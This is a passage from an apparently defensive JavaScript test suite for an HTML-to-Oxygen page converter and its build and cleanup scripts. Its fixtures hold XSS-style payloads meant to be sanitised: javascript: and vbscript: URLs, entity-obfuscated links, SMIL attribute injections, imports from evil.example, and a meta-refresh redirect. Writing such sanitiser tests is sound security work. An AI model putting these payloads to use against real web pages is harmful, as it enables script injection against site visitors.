      assert.strictEqual(shared.checkUrlSafety('data&#x3a;text/html,<script>1</script>', 'image').dangerous, true);
      assert.strictEqual(shared.checkUrlSafety(SVG_LOGO_BLUE, 'image').dangerous, false);

      const h1Html = writeHtml(tmp, 'h1-smil-link-import.html', `<!doctype html><html><head><style>
        @import url("https://evil.example/a.css");
        .ok { color: #111; }
      </style></head><body>
        <link rel="stylesheet" href="https://evil.example/body.css">
        <link rel="import" href="https://evil.example/imp.html">
        <p class="ok">Safe</p>
        <svg width="40" height="40">
          <a href="#"><set attributeName="href" to="javascript:alert(1)"/><circle r="10" cx="10" cy="10"/></a>
          <a href="#"><animate attributeName="xlink:href" values="https://ok.example;javascript:alert(2)" dur="5s"/></a>
          <rect width="10" height="10"><animateTransform attributeName="onclick" to="alert(3)"/></rect>
          <rect width="10" height="10"><animateMotion attributeName="onbegin" to="alert(4)"/></rect>
          <rect width="10" height="10"><animate attributeName="x" from="&#106;avascript:alert(5)" by="vbscript:alert(6)" values="0; data:text/html,hi"/></rect>
          <rect width="10" height="10"><set attributeName="fill" to="red"/></rect>
        </svg>
        <a href="&#x6a;avascript:alert(7)">EntityLink</a>
      </body></html>`);

      for (const mode of ['preserve', 'merged']) {
        const res = await convert.convertHtmlToOxygen({ input: h1Html, prefix: `h1${mode[0]}-`, mode, offline: true });
        assert(!/@import/i.test(res.css), `${mode}: @import must not be emitted`);
        assert(!/<link\b/i.test(res.fragment), `${mode}: body <link> must be removed:\n${res.fragment}`);
        assert(!/attributeName="href"|attributeName="xlink:href"|attributeName="onclick"|attributeName="onbegin"/i.test(res.fragment), `${mode}: dangerous SMIL element survived:\n${res.fragment}`);
        assert(!/javascript:|vbscript:|data:text\/html/i.test(res.fragment), `${mode}: dangerous URL scheme survived:\n${res.fragment}`);
        // Benign SMIL <set attributeName="fill" to="red"> survives
        assert(/attributeName="fill"/i.test(res.fragment), `${mode}: benign SMIL fill animation should survive`);

        const kinds = new Set(res.report.removed_active_content.map((x) => x.kind));
        for (const k of ['css_import', 'link_element', 'svg_animation', 'dangerous_url_attr']) {
          assert(kinds.has(k), `${mode}: missing removed_active_content kind "${k}"; got ${[...kinds].join(', ')}`);
        }
        const smilRemovals = res.report.removed_active_content.filter((x) => x.kind === 'svg_animation');
        assert.strictEqual(smilRemovals.length, 4, `${mode}: expected 4 SMIL element removals, got ${smilRemovals.length}`);
        const linkRemovals = res.report.removed_active_content.filter((x) => x.kind === 'link_element');
        assert.strictEqual(linkRemovals.length, 2, `${mode}: expected 2 body <link> removals, got ${linkRemovals.length}`);
      }
    });

    await test('M4 regression: removed_active_content is accurate, carries locations, includes keyframes/image-set, and matches across preserve & merged', async () => {
      const m4Html = writeHtml(tmp, 'm4-report.html', `<!doctype html><html><head><style>
        @import url("https://evil.example/imp.css");
        .bg { background: url("javascript:alert(3)"); }
        .bg2 { background-image: -webkit-image-set("javascript:alert(4)" 1x); }
        .bg3 { background-image: url("data:text/html,hi"); }
        @keyframes spin { from { background: url(javascript:alert(5)); } to { opacity: 1; } }
        .anim { animation: spin 1s; color: #111; }
      </style></head><body>
        <div class="bg">bg</div>
        <div class="bg2">bg2</div>
        <div class="bg3">bg3</div>
        <div class="anim">an</div>
        <div style="background:url(javascript:alert(18));color:blue">st</div>
        <div style="background-image:url('data:text/html,x')">st2</div>
        <template><p>tpl</p></template>
      </body></html>`);

      const rPres = await convert.convertHtmlToOxygen({ input: m4Html, prefix: 'm4-', mode: 'preserve', offline: true });
      const rMrg = await convert.convertHtmlToOxygen({ input: m4Html, prefix: 'm4-', mode: 'merged', offline: true });

      assert.deepStrictEqual(
        rPres.report.removed_active_content,
        rMrg.report.removed_active_content,
        `preserve and merged removed_active_content must be identical:\npreserve=${JSON.stringify(rPres.report.removed_active_content, null, 2)}\nmerged=${JSON.stringify(rMrg.report.removed_active_content, null, 2)}`
      );

      // Expected 8 exact source items: @import + .bg + .bg2 + .bg3 + @keyframes spin from + 2 inline styles + <template>
      assert.strictEqual(
        rPres.report.removed_active_content.length,
        8,
        `expected 8 exact removals, got ${rPres.report.removed_active_content.length}: ${JSON.stringify(rPres.report.removed_active_content, null, 2)}`
      );
      for (const item of rPres.report.removed_active_content) {
        assert(item.kind && item.action, `item missing kind/action: ${JSON.stringify(item)}`);
        assert(item.location && typeof item.location === 'string', `item missing location hint: ${JSON.stringify(item)}`);
        assert(item.element || item.attr || item.property, `item missing element/attr/property: ${JSON.stringify(item)}`);
      }
      assert(rPres.report.removed_active_content.some((x) => x.location.includes('@keyframes spin')));
      assert(rPres.report.removed_active_content.some((x) => x.location === '.bg2' && x.detail.includes('image-set')));
      const tpl = rPres.report.removed_active_content.find((x) => x.kind === 'template');
      assert(tpl && tpl.detail === '<template>', `template detail should not repeat "removed": ${JSON.stringify(tpl)}`);
    });

    await test('convert.cjs refuses meta-refresh redirect / browser error page and warns on local relative assets', async () => {
      const redirHtml = writeHtml(tmp, 'meta-refresh.html', `<!doctype html><html><head>
        <meta http-equiv="refresh" content="0;url=https://evil.example/away">
      </head><body><p>Redirecting</p></body></html>`);
      await assert.rejects(
        () => convert.convertHtmlToOxygen({ input: redirHtml, prefix: 'rd-', offline: true }),
        /Refused:.*(?:browser error page|redirected)/i
      );

      const relHtml = writeHtml(tmp, 'local-rel.html', `<!doctype html><html><head><style>
        .bg { background-image: url("img/bg.png"); }
      </style></head><body>
        <div class="bg"><img src="img/hero.png" alt="Hero"><img src="https://example.com/ok.png" alt="OK"></div>
      </body></html>`);
      const res = await convert.convertHtmlToOxygen({ input: relHtml, prefix: 'rl-', mode: 'preserve', offline: true });
      const urls = (res.report.local_assets || []).map((a) => a.url);
      assert(urls.includes('img/hero.png') && urls.includes('img/bg.png'), `expected relative assets warned: ${JSON.stringify(res.report.local_assets)}`);
      assert(!urls.includes('https://example.com/ok.png'), 'absolute https URL must not be warned as local asset');
      assert(res.report.warnings.some((w) => w.includes('img/hero.png') && w.includes('data URI')));
    });

    await test('Item A: <li> and element font inheritance preserved in convert.cjs and Oxygen-wrapped <li> passes verify.cjs', async () => {
      const listHtml = writeHtml(tmp, 'li-inherit.html', `<!doctype html><html><head>
        <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter:wght@400;700&display=swap">
        <style>
          body { font-family: "Inter", sans-serif; color: #0f172a; }
          button { font-family: inherit; }
          ul { list-style: none; padding: 0; }
        </style>
      </head><body>
        <ul><li>First plan item</li><li>Second plan item</li></ul>
        <button>Action</button>
        <table><tr><th>Col</th><td>Val</td></tr></table>
        <details><summary>Toggle</summary><p>More</p></details>
        <blockquote>Quote text</blockquote>
        <figure><figcaption>Caption text</figcaption></figure>
      </body></html>`);
      for (const mode of ['preserve', 'merged']) {
        const res = await convert.convertHtmlToOxygen({ input: listHtml, prefix: `li${mode[0]}-`, mode, offline: true });
        assert(/font-family:\s*["']?Inter["']?/.test(res.css), `${mode}: body must carry Inter:\n${res.css}`);
        // Inherited elements must NOT get an explicit generic font-family override
        assert(!/font-family:\s*sans-serif/.test(res.css), `${mode}: inherited elements must not get explicit sans-serif:\n${res.css}`);
      }

      // Verify: ref has direct <li> text with serif; live has Oxygen <li class="oxy-container"><div class="oxy-text"> inheriting serif -> PASS (0 font-family, 0 extra_text)
      const refLi = writeHtml(tmp, 'v-li-ref.html', `<!doctype html><html><head><style>
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body { font-family: Georgia, serif; color: #111; padding: 20px; }
        ul { list-style: none; }
      </style></head><body><ul><li>Inherited list item one</li><li>Inherited list item two</li></ul></body></html>`);
      const liveLiOkHtml = `<!doctype html><html><head><style>
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body { font-family: system-ui, sans-serif; margin: 0; }
        .pg-page { font-family: Georgia, serif; color: #111; padding: 20px; }
        ul { list-style: none; }
      </style></head><body><main id="oxy-main"><div class="oxy-container oxy-container-900-100 pg-page">
        <ul class="oxy-container oxy-container-900-101">
          <li class="oxy-container oxy-container-900-102"><div class="oxy-text oxy-text-900-103">Inherited list item one</div></li>
          <li class="oxy-container oxy-container-900-104"><div class="oxy-text oxy-text-900-105">Inherited list item two</div></li>
        </ul>
      </div></main></body></html>`;
      const liveLiOk = writeHtml(tmp, 'v-li-live-ok.html', liveLiOkHtml);
      const repLiOk = await verify.verifyPages({
        reference: refLi,
        live: liveLiOk,
        widths: [1440],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(repLiOk.verdict, 'pass', `Oxygen-wrapped <li> inheriting same font must pass: ${JSON.stringify(repLiOk.findings)}`);
      assert.strictEqual(repLiOk.summary.findings_count, 0);

      // If Oxygen-wrapped <li> actually overrides font to monospace, verifier MUST catch it
      const liveLiWrongFont = writeHtml(tmp, 'v-li-live-badfont.html', liveLiOkHtml.replace('oxy-text-900-103">', 'oxy-text-900-103" style="font-family:monospace">'));
      const repLiBadFont = await verify.verifyPages({
        reference: refLi,
        live: liveLiWrongFont,
        widths: [1440],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(repLiBadFont.verdict, 'fail');
      assert(repLiBadFont.findings.some((f) => f.kind === 'style_mismatch' && f.property === 'font-family'), `expected font-family finding: ${JSON.stringify(repLiBadFont.findings)}`);

      // If Oxygen-wrapped <li> alters text inside <div class="oxy-text">, verifier MUST catch text_mismatch
      const liveLiWrongText = writeHtml(tmp, 'v-li-live-badtext.html', liveLiOkHtml.replace('Inherited list item one', 'Corrupted list item one'));
      const repLiBadText = await verify.verifyPages({
        reference: refLi,
        live: liveLiWrongText,
        widths: [1440],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(repLiBadText.verdict, 'fail');
      assert(repLiBadText.findings.some((f) => f.kind === 'text_mismatch'));

      // <li> with static inline ::before wraps direct text in <span> so Oxygen's block <div class="oxy-text"> does not force a line break
      const liBeforeHtml = writeHtml(
        tmp,
        'li-inline-before.html',
        `<!doctype html><html><head><style>
          body { font-family: Arial, sans-serif; }
          ul.arrow li::before { content: "→ "; color: #dc2626; }
        </style></head><body>
          <ul class="arrow"><li>Arrow item</li></ul>
          <ul class="plain"><li>Plain item</li></ul>
        </body></html>`
      );
      for (const mode of ['preserve', 'merged']) {
        const liBeforeOut = await convert.convertHtmlToOxygen({ input: liBeforeHtml, prefix: `lb${mode[0]}-`, mode, offline: true });
        assert(/<li[^>]*><span>Arrow item<\/span><\/li>/.test(liBeforeOut.html), `${mode}: expected <li> with inline ::before to wrap direct text in <span>; got:\n${liBeforeOut.html}`);
        assert(/<li[^>]*>Plain item<\/li>/.test(liBeforeOut.html), `${mode}: plain <li> without inline ::before should remain unwrapped; got:\n${liBeforeOut.html}`);
      }
    });

    console.log('\n6. Mocked abilities tests for build.cjs & cleanup.cjs safety');

    await test('build.cjs rebuild: refuses unmarked post, preserves old content on import failure, imports before deleting, preserves hover/descendant selectors', async () => {
      const bDir = path.join(tmp, 'mock-build');
      fs.mkdirSync(bDir, { recursive: true });
      const frag = `<style>
@keyframes lp-fade { from { opacity: 0; } to { opacity: 1; } }
.lp-page { color: #111; }
.lp-card { padding: 16px; }
.lp-card:hover { background-color: #f1f5f9; }
.lp-card:hover .lp-title { color: #2563eb; }
.lp-card > .lp-child { margin-top: 8px; }
</style>
<div class="lp-page" data-oxy-skill-prefix="lp-" data-oxy-skill-collection="lp"><div class="lp-card"><h2 class="lp-title">T</h2><p class="lp-child">C</p></div></div>`;
      fs.writeFileSync(path.join(bDir, 'fragment.html'), frag, 'utf8');
      fs.writeFileSync(path.join(bDir, 'report.json'), JSON.stringify({ prefix: 'lp-', collection: 'lp', variables_collection: 'lp' }), 'utf8');

      const dummyCfg = { url: 'https://mock.test', user: 'u', password: 'p', insecure: false };

      // 1. Unmarked post MUST be refused without --force
      await assert.rejects(
        () =>
          build.buildPage({
            inputPath: bDir,
            postId: 500,
            status: 'publish',
            postType: 'page',
            pruneStale: true,
            cfg: dummyCfg,
            runAbility: async (_cfg, ab) => {
              if (ab === 'oxygen/get-post-tree') {
                return { root: { id: 1, children: [{ id: 100, data: { properties: {} } }] } };
              }
              throw new Error(`Unexpected call ${ab}`);
            },
          }),
        /Refused: post 500 has no "data-oxy-skill-prefix" marker/
      );

      // 2. Rebuild failure during html-to-page MUST NOT delete old root elements!
      const callsOnFail = [];
      await assert.rejects(
        () =>
          build.buildPage({
            inputPath: bDir,
            postId: 501,
            status: 'publish',
            postType: 'page',
            pruneStale: true,
            cfg: dummyCfg,
            runAbility: async (_cfg, ab) => {
              callsOnFail.push(ab);
              if (ab === 'oxygen/get-post-tree') {
                return {
                  root: {
                    id: 1,
                    children: [
                      {
                        id: 200,
                        data: {
                          properties: {
                            settings: {
                              advanced: {
                                attributes: [
                                  { name: 'data-oxy-skill-prefix', value: 'lp-' },
                                  { name: 'data-oxy-skill-collection', value: 'lp' },
                                ],
                              },
                            },
                          },
                        },
                      },
                    ],
                  },
                };
              }
              if (ab === 'oxygen/html-to-page') throw new Error('Simulated import error');
              throw new Error(`Should not have called ${ab}`);
            },
          }),
        /Simulated import error/
      );
      assert(!callsOnFail.includes('oxygen/edit-post'), `edit-post must NEVER be called before html-to-page succeeds; got ${callsOnFail}`);

      // 3. Successful rebuild imports FIRST, deletes old root SECOND, prunes ONLY genuinely stale selectors & children (keeping hover/descendant/child rules!)
      const callsOnOk = [];
      const deletedSelIds = [];
      const storeSelectors = [
        { id: 's-page', name: 'lp-page', type: 'class', collection: 'lp', children: [] },
        {
          id: 's-card',
          name: 'lp-card',
          type: 'class',
          collection: 'lp',
          children: [
            { id: 'c-hov', name: '&:hover', type: 'custom', collection: 'lp' },
            { id: 'c-hov-title', name: '&:hover .lp-title', type: 'custom', collection: 'lp' },
            { id: 'c-child', name: '& > .lp-child', type: 'custom', collection: 'lp' },
            { id: 'c-stale-child', name: '&:hover .lp-removed', type: 'custom', collection: 'lp' },
          ],
        },
        { id: 's-title', name: 'lp-title', type: 'class', collection: 'lp', children: [] },
        { id: 's-child', name: 'lp-child', type: 'class', collection: 'lp', children: [] },
        { id: 's-kf-live', name: '@keyframes lp-fade', type: 'custom', collection: 'lp', children: [] },
        { id: 's-kf-stale', name: '@keyframes lp-old', type: 'custom', collection: 'lp', children: [] },
        { id: 's-stale', name: 'lp-old-banner', type: 'class', collection: 'lp', children: [] },
        // Foreign page sharing prefix lp-home- in separate collection MUST NEVER be touched!
        { id: 's-foreign-page', name: 'lp-home-page', type: 'class', collection: 'lp-home', children: [] },
        { id: 's-foreign-hero', name: 'lp-home-hero', type: 'class', collection: 'lp-home', children: [] },
      ];

      const buildOutFile = path.join(bDir, 'build.json');
      const resOk = await build.buildPage({
        inputPath: bDir,
        postId: 501,
        status: 'publish',
        postType: 'page',
        pruneStale: true,
        outPath: buildOutFile,
        cfg: dummyCfg,
        runAbility: async (_cfg, ab, input) => {
          callsOnOk.push(ab);
          if (ab === 'oxygen/get-post-tree') {
            return {
              root: {
                id: 1,
                children: [
                  {
                    id: 200,
                    data: {
                      properties: {
                        settings: {
                          advanced: {
                            attributes: [
                              { name: 'data-oxy-skill-prefix', value: 'lp-' },
                              { name: 'data-oxy-skill-collection', value: 'lp' },
                            ],
                          },
                        },
                      },
                    },
                  },
                ],
              },
            };
          }
          if (ab === 'oxygen/html-to-page') {
            return { success: true, inserted_element_ids: [300], created_selectors: 5, created_variables: 0, warnings: [] };
          }
          if (ab === 'oxygen/edit-post') {
            return { success: true };
          }
          if (ab === 'oxygen/get-css-selectors') {
            const cols = input.collections || [];
            return { selectors: storeSelectors.filter((s) => cols.includes(s.collection) && !deletedSelIds.includes(s.id)) };
          }
          if (ab === 'oxygen/delete-css-selectors') {
            deletedSelIds.push(...input.ids);
            return { success: true, deleted: input.ids };
          }
          if (ab === 'oxygen/get-css-variables') {
            return { variables: [] };
          }
          if (ab === 'oxygen/change-post-status') {
            return { success: true, status: 'publish', url: 'https://mock.test/lp/' };
          }
          throw new Error(`Unexpected ability ${ab}`);
        },
      });

      assert(callsOnOk.indexOf('oxygen/html-to-page') < callsOnOk.indexOf('oxygen/edit-post'), `html-to-page must run BEFORE edit-post delete: ${callsOnOk}`);
      assert.deepStrictEqual(resOk.deleted_previous_ids, [200]);
      assert.deepStrictEqual(deletedSelIds.sort(), ['c-stale-child', 's-kf-stale', 's-stale'].sort(), `only genuinely stale selector/child/keyframe should be pruned; got ${deletedSelIds}`);
      assert(!deletedSelIds.includes('c-hov') && !deletedSelIds.includes('c-hov-title') && !deletedSelIds.includes('c-child') && !deletedSelIds.includes('s-kf-live'), 'hover/descendant/child/active @keyframes rules must survive rebuild');
      assert(!deletedSelIds.includes('s-foreign-page') && !deletedSelIds.includes('s-foreign-hero'), 'foreign lp-home-* selectors must NEVER be touched');
      assert(resOk.manifest && Array.isArray(resOk.manifest.selectors) && resOk.manifest.selectors.some((s) => s.name === '@keyframes lp-fade'), 'build.json manifest must include page @keyframes selectors');
    });

    await test('cleanup.cjs: dry-run lists names, refuses prefix collisions & prefix-only without --force-prefix, manifest & marker cleanup isolate pages', async () => {
      const dummyCfg = { url: 'https://mock.test', user: 'u', password: 'p', insecure: false };
      let liveSelectors = [
        { id: 's1', name: 'lp-page', type: 'class', collection: 'lp', children: [] },
        { id: 's2', name: 'lp-card', type: 'class', collection: 'lp', children: [{ id: 's2h', name: '&:hover', type: 'custom', collection: 'lp' }] },
        { id: 's2kf', name: '@keyframes lp-fade', type: 'custom', collection: 'lp', children: [] },
        { id: 's3', name: 'lp-home-page', type: 'class', collection: 'lp-home', children: [] },
        { id: 's4', name: 'lp-home-hero', type: 'class', collection: 'lp-home', children: [] },
      ];
      let liveVars = [
        { id: 'v1', cssVariableName: 'lp-accent', collection: 'lp' },
        { id: 'v2', cssVariableName: 'lp-home-accent', collection: 'lp-home' },
      ];
      const trashed = [];

      const mockRun = async (_cfg, ab, input) => {
        if (ab === 'oxygen/get-css-selectors') {
          let list = liveSelectors;
          if (input.collections) list = list.filter((s) => input.collections.includes(s.collection));
          if (input.search) list = list.filter((s) => s.name.toLowerCase().includes(input.search.toLowerCase()));
          if (input.ids) list = list.filter((s) => input.ids.includes(s.id));
          return { selectors: list };
        }
        if (ab === 'oxygen/get-css-variables') {
          let list = liveVars;
          if (input.collections) list = list.filter((v) => input.collections.includes(v.collection));
          if (input.search) list = list.filter((v) => v.cssVariableName.toLowerCase().includes(input.search.toLowerCase()));
          if (input.ids) list = list.filter((v) => input.ids.includes(v.id));
          return { variables: list };
        }
        if (ab === 'oxygen/delete-css-selectors') {
          liveSelectors = liveSelectors.filter((s) => !input.ids.includes(s.id));
          return { success: true, deleted: input.ids };
        }
        if (ab === 'oxygen/delete-css-variables') {
          liveVars = liveVars.filter((v) => !input.ids.includes(v.id));
          return { success: true, deleted: input.ids };
        }
        if (ab === 'oxygen/get-post-tree') {
          if (input.post_id === 700) {
            return {
              root: {
                id: 1,
                children: [
                  {
                    id: 10,
                    data: {
                      properties: {
                        settings: {
                          advanced: {
                            attributes: [
                              { name: 'data-oxy-skill-prefix', value: 'lp-' },
                              { name: 'data-oxy-skill-collection', value: 'lp' },
                            ],
                          },
                        },
                      },
                    },
                  },
                ],
              },
            };
          }
          return { root: { id: 1, children: [{ id: 11, data: { properties: {} } }] } };
        }
        if (ab === 'oxygen/change-post-status') {
          trashed.push(input.post_id);
          return { success: true, status: 'trash' };
        }
        throw new Error(`Unexpected ability ${ab}`);
      };

      // 1. Prefix-only cleanup of lp- when lp-home- exists MUST REFUSE (even on dry-run and even with --force-prefix!)
      await assert.rejects(
        () => cleanup.cleanup({ prefix: 'lp-', dryRun: true, cfg: dummyCfg, runAbility: mockRun }),
        /belong to another registered page prefix or collection/
      );
      await assert.rejects(
        () => cleanup.cleanup({ prefix: 'lp-', forcePrefix: true, cfg: dummyCfg, runAbility: mockRun }),
        /belong to another registered page prefix or collection/
      );

      // 2. Prefix-only cleanup of non-colliding lp-home- without --force-prefix: dry-run lists names, actual delete refused!
      const dryHome = await cleanup.cleanup({ prefix: 'lp-home-', dryRun: true, cfg: dummyCfg, runAbility: mockRun });
      assert.strictEqual(dryHome.dry_run, true);
      assert.strictEqual(dryHome.requires_force_prefix, true);
      assert.deepStrictEqual(dryHome.matched_selector_names, ['lp-home-page', 'lp-home-hero']);
      assert.deepStrictEqual(dryHome.matched_variable_names, ['--lp-home-accent']);

      await assert.rejects(
        () => cleanup.cleanup({ prefix: 'lp-home-', dryRun: false, forcePrefix: false, cfg: dummyCfg, runAbility: mockRun }),
        /Refused prefix-only cleanup/
      );

      // 3. Unmarked post 701 MUST be refused without --force
      await assert.rejects(
        () => cleanup.cleanup({ postIds: [701], cfg: dummyCfg, runAbility: mockRun }),
        /no "data-oxy-skill-prefix" marker/
      );

      // 4. Marked post 700 dry-run lists exact names in collection "lp" only (including prefixed @keyframes), and real run deletes ONLY lp-* (leaving lp-home-* intact!)
      const dryLp = await cleanup.cleanup({ postIds: [700], dryRun: true, cfg: dummyCfg, runAbility: mockRun });
      assert.deepStrictEqual(dryLp.matched_selector_names, ['lp-page', 'lp-card', 'lp-card > &:hover', '@keyframes lp-fade']);
      assert.deepStrictEqual(dryLp.matched_variable_names, ['--lp-accent']);

      const delLp = await cleanup.cleanup({ postIds: [700], cfg: dummyCfg, runAbility: mockRun });
      assert.strictEqual(delLp.success, true);
      assert.strictEqual(delLp.remaining_selectors, 0);
      assert.strictEqual(delLp.remaining_variables, 0);
      assert.deepStrictEqual(trashed, [700]);
      // lp-home-* MUST still be completely untouched!
      assert.deepStrictEqual(liveSelectors.map((s) => s.name), ['lp-home-page', 'lp-home-hero']);
      assert.deepStrictEqual(liveVars.map((v) => v.cssVariableName), ['lp-home-accent']);

      // 5. Manifest-based cleanup deletes lp-home-* cleanly
      const manifestFile = path.join(tmp, 'home-build.json');
      fs.writeFileSync(
        manifestFile,
        JSON.stringify({
          post_id: 702,
          prefix: 'lp-home-',
          collection: 'lp-home',
          variables_collection: 'lp-home',
          manifest: {
            collection: 'lp-home',
            variables_collection: 'lp-home',
            selectors: [{ id: 's3', name: 'lp-home-page' }, { id: 's4', name: 'lp-home-hero' }],
            variables: [{ id: 'v2', name: 'lp-home-accent' }],
          },
        }),
        'utf8'
      );
      const delHome = await cleanup.cleanup({ manifestPath: manifestFile, force: true, cfg: dummyCfg, runAbility: mockRun });
      assert.strictEqual(delHome.success, true);
      assert.strictEqual(liveSelectors.length, 0);
      assert.strictEqual(liveVars.length, 0);
    });

    await test('H2 regression: convert.cjs prefixes @keyframes & animation refs (no double-prefix); rebuild/cleanup keep foreign keyframes; new build refuses colliding collection', async () => {
      // (a) convert.cjs prefixes @keyframes and rewrites animation / animation-name without double-prefixing
      const kfHtml = writeHtml(tmp, 'h2-keyframes.html', `<!doctype html><html><head><style>
        @keyframes spin { from { transform: rotate(0deg); } to { transform: rotate(360deg); } }
        @keyframes kf-already { from { opacity: 0; } to { opacity: 1; } }
        .a { animation: spin 1s linear infinite, kf-already 0.4s cubic-bezier(0.2, 0.4, 0.6, 1) both; }
        .b { animation-name: spin, kf-already; animation-duration: 2s; }
      </style></head><body><div class="a">A</div><div class="b">B</div></body></html>`);

      for (const mode of ['preserve', 'merged']) {
        const res = await convert.convertHtmlToOxygen({ input: kfHtml, prefix: 'kf-', mode, offline: true });
        assert(res.css.includes('@keyframes kf-spin'), `${mode}: expected @keyframes kf-spin in:\n${res.css}`);
        assert(res.css.includes('@keyframes kf-already'), `${mode}: expected @keyframes kf-already in:\n${res.css}`);
        assert(!res.css.includes('kf-kf-already'), `${mode}: must not double-prefix keyframes:\n${res.css}`);
        assert(!/@keyframes\s+spin\b/.test(res.css), `${mode}: unprefixed @keyframes spin must not survive:\n${res.css}`);
        assert(/\bkf-spin\b/.test(res.css.replace(/@keyframes\s+kf-spin[\s\S]*?\n\}/, '')), `${mode}: animation reference must be rewritten to kf-spin:\n${res.css}`);
      }

      // (b) Rebuild pruning and cleanup NEVER delete foreign/unprefixed @keyframes in the same collection
      const dummyCfg = { url: 'https://mock.test', user: 'u', password: 'p', insecure: false };
      const bDir = path.join(tmp, 'h2-brand');
      fs.mkdirSync(bDir, { recursive: true });
      fs.writeFileSync(
        path.join(bDir, 'fragment.html'),
        '<style>@keyframes brand-pulse { from { opacity: 0.5; } to { opacity: 1; } } .brand-page { color: #111; }</style><div class="brand-page" data-oxy-skill-prefix="brand-" data-oxy-skill-collection="brand">x</div>',
        'utf8'
      );
      fs.writeFileSync(path.join(bDir, 'report.json'), JSON.stringify({ prefix: 'brand-', collection: 'brand', variables_collection: 'brand' }), 'utf8');

      let storeSels = [
        { id: 'o-kf', name: '@keyframes spin', type: 'custom', collection: 'brand' },
        { id: 'o-cls', name: 'site-header', type: 'class', collection: 'brand' },
        { id: 'p-page', name: 'brand-page', type: 'class', collection: 'brand' },
        { id: 'p-kf-live', name: '@keyframes brand-pulse', type: 'custom', collection: 'brand' },
        { id: 'p-kf-old', name: '@keyframes brand-old', type: 'custom', collection: 'brand' },
      ];
      let storeVars = [
        { id: 'o-var', cssVariableName: 'site-color', collection: 'brand' },
        { id: 'p-var', cssVariableName: 'brand-accent', collection: 'brand' },
      ];
      const deletedIds = [];
      const mockStore = async (_cfg, ab, input) => {
        if (ab === 'oxygen/get-post-tree') {
          return {
            root: {
              id: 1,
              children: [
                {
                  id: 10,
                  data: {
                    properties: {
                      settings: {
                        advanced: {
                          attributes: [
                            { name: 'data-oxy-skill-prefix', value: 'brand-' },
                            { name: 'data-oxy-skill-collection', value: 'brand' },
                          ],
                        },
                      },
                    },
                  },
                },
              ],
            },
          };
        }
        if (ab === 'oxygen/get-css-selectors') {
          let list = storeSels;
          if (input.collections) list = list.filter((s) => input.collections.includes(s.collection));
          if (input.ids) list = list.filter((s) => input.ids.includes(s.id));
          if (input.search) list = list.filter((s) => s.name.includes(input.search));
          return { selectors: list };
        }
        if (ab === 'oxygen/get-css-variables') {
          let list = storeVars;
          if (input.collections) list = list.filter((v) => input.collections.includes(v.collection));
          if (input.ids) list = list.filter((v) => input.ids.includes(v.id));
          return { variables: list };
        }
        if (ab === 'oxygen/delete-css-selectors') {
          deletedIds.push(...input.ids);
          storeSels = storeSels.filter((s) => !input.ids.includes(s.id));
          return { success: true, deleted: input.ids };
        }
        if (ab === 'oxygen/delete-css-variables') {
          storeVars = storeVars.filter((v) => !input.ids.includes(v.id));
          return { success: true, deleted: input.ids };
        }
        if (ab === 'oxygen/create-post') return { post_id: 901, status: 'draft', url: 'https://mock.test/brand/' };
        if (ab === 'oxygen/html-to-page') return { success: true, inserted_element_ids: [50], created_selectors: 2, created_variables: 0 };
        if (ab === 'oxygen/edit-post') return { success: true };
        if (ab === 'oxygen/change-post-status') return { success: true, status: input.status, url: 'https://mock.test/brand/' };
        throw new Error(`Unexpected ability ${ab}`);
      };

      // (c) NEW build into existing collection containing foreign records MUST refuse unless --force
      await assert.rejects(
        () => build.buildPage({ inputPath: bDir, title: 'Brand Page', status: 'publish', postType: 'page', cfg: dummyCfg, runAbility: mockStore }),
        /Refused: target collection "brand" already exists.*Choose another --prefix/
      );
      // With --force it is allowed
      const forced = await build.buildPage({ inputPath: bDir, title: 'Brand Page', status: 'publish', postType: 'page', force: true, cfg: dummyCfg, runAbility: mockStore });
      assert.strictEqual(forced.post_id, 901);

      // Rebuild prune must delete ONLY brand-old, NEVER owner's @keyframes spin or site-header
      const rebuilt = await build.buildPage({ inputPath: bDir, postId: 5, status: 'publish', postType: 'page', pruneStale: true, cfg: dummyCfg, runAbility: mockStore });
      assert.deepStrictEqual(deletedIds, ['p-kf-old'], `rebuild should prune only prefixed stale keyframe; got ${deletedIds}`);
      assert(storeSels.some((s) => s.id === 'o-kf') && storeSels.some((s) => s.id === 'o-cls'), 'owner keyframe & class must remain intact');
      assert(!rebuilt.manifest.selectors.some((s) => s.id === 'o-kf'), 'manifest must never record foreign @keyframes spin');

      // Cleanup by --post-id deletes only brand-* selectors, variables, and prefixed keyframes, leaving owner's @keyframes spin, site-header, --site-color untouched
      const cl = await cleanup.cleanup({ postIds: [5], cfg: dummyCfg, runAbility: mockStore });
      assert.strictEqual(cl.success, true);
      assert.deepStrictEqual(storeSels.map((s) => s.id).sort(), ['o-cls', 'o-kf']);
      assert.deepStrictEqual(storeVars.map((v) => v.id), ['o-var']);
    });

    await test('M1 regression: cleanup.cjs --collection requires --prefix (no force bypass) and deletes only within prefix boundary', async () => {
      const dummyCfg = { url: 'https://mock.test', user: 'u', password: 'p', insecure: false };
      let storeSels = [
        { id: 'o-kf', name: '@keyframes spin', type: 'custom', collection: 'brand' },
        { id: 'o-cls', name: 'site-header', type: 'class', collection: 'brand' },
        { id: 'p-cls', name: 'brand-hero', type: 'class', collection: 'brand' },
        { id: 'p-kf', name: '@keyframes brand-fade', type: 'custom', collection: 'brand' },
      ];
      let storeVars = [
        { id: 'o-v', cssVariableName: 'site-bg', collection: 'brand' },
        { id: 'p-v', cssVariableName: 'brand-bg', collection: 'brand' },
      ];
      const mockRun = async (_cfg, ab, input) => {
        if (ab === 'oxygen/get-css-selectors') return { selectors: storeSels.filter((s) => !input.collections || input.collections.includes(s.collection)) };
        if (ab === 'oxygen/get-css-variables') return { variables: storeVars.filter((v) => !input.collections || input.collections.includes(v.collection)) };
        if (ab === 'oxygen/delete-css-selectors') {
          storeSels = storeSels.filter((s) => !input.ids.includes(s.id));
          return { success: true, deleted: input.ids };
        }
        if (ab === 'oxygen/delete-css-variables') {
          storeVars = storeVars.filter((v) => !input.ids.includes(v.id));
          return { success: true, deleted: input.ids };
        }
        throw new Error(`Unexpected ${ab}`);
      };

